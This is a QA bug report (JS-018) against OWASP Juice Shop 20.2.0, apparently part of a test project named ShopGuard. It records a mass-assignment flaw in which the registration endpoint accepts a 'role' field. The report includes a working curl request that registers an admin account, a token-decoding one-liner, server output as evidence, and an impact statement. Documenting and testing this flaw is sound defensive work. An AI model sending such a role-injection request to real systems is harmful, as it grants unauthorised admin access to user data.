# JS-018 Registration accepts a role, so anyone can sign up as admin

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-29                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API3:2023 Broken Object Property Level Authorization (mass assignment)                    |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/registration.spec.ts` (`DEFECTS.roleAssignment`)                                             |

## Preconditions

None. The steps create one throwaway admin account, which stays until the app is reset (`npm run env:reset`
locally; CI discards the container).

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
ADMIN_EMAIL="sg+$PREFIX-admin@shopguard.test"
curl -s -w '\nHTTP %{http_code}\n' -X POST "$BASE/api/Users" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$ADMIN_EMAIL\",\"password\":\"$PASSWORD\",\"passwordRepeat\":\"$PASSWORD\",\"role\":\"admin\"}"
# The token issued at login carries the role.
login "$ADMIN_EMAIL" "$PASSWORD" | jget authentication.token | cut -d. -f2 \
  | node -e 'let s="";process.stdin.on("data",(d)=>(s+=d)).on("end",()=>console.log("role in token:",JSON.parse(Buffer.from(s.trim(),"base64url")).data.role))'
```

Then sign in with that account in a browser and open `/#/administration`.

## Expected

The server ignores `role` in a registration request (or rejects it with HTTP 400) and creates a customer.

## Actual

HTTP 201 with `"role":"admin"`. The login token carries `role: admin`, and the administration page opens for the
account. The same page does not render for an ordinary customer.

## Evidence

```text
{"status":"success","data":{"username":"","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/defaultAdmin.png","isActive":true,"id":92,"email":"sg+forkc-8-admin@shopguard.test","role":"admin",...}}
HTTP 201
role in token: admin
browser, /#/administration: self-registered admin -> "Administration" page rendered; ordinary customer -> not rendered
```

## Impact

Full privilege escalation for anyone who can send one HTTP request: every check that trusts the role in the token
now grants admin rights, including the administration page with all registered users and customer feedback.
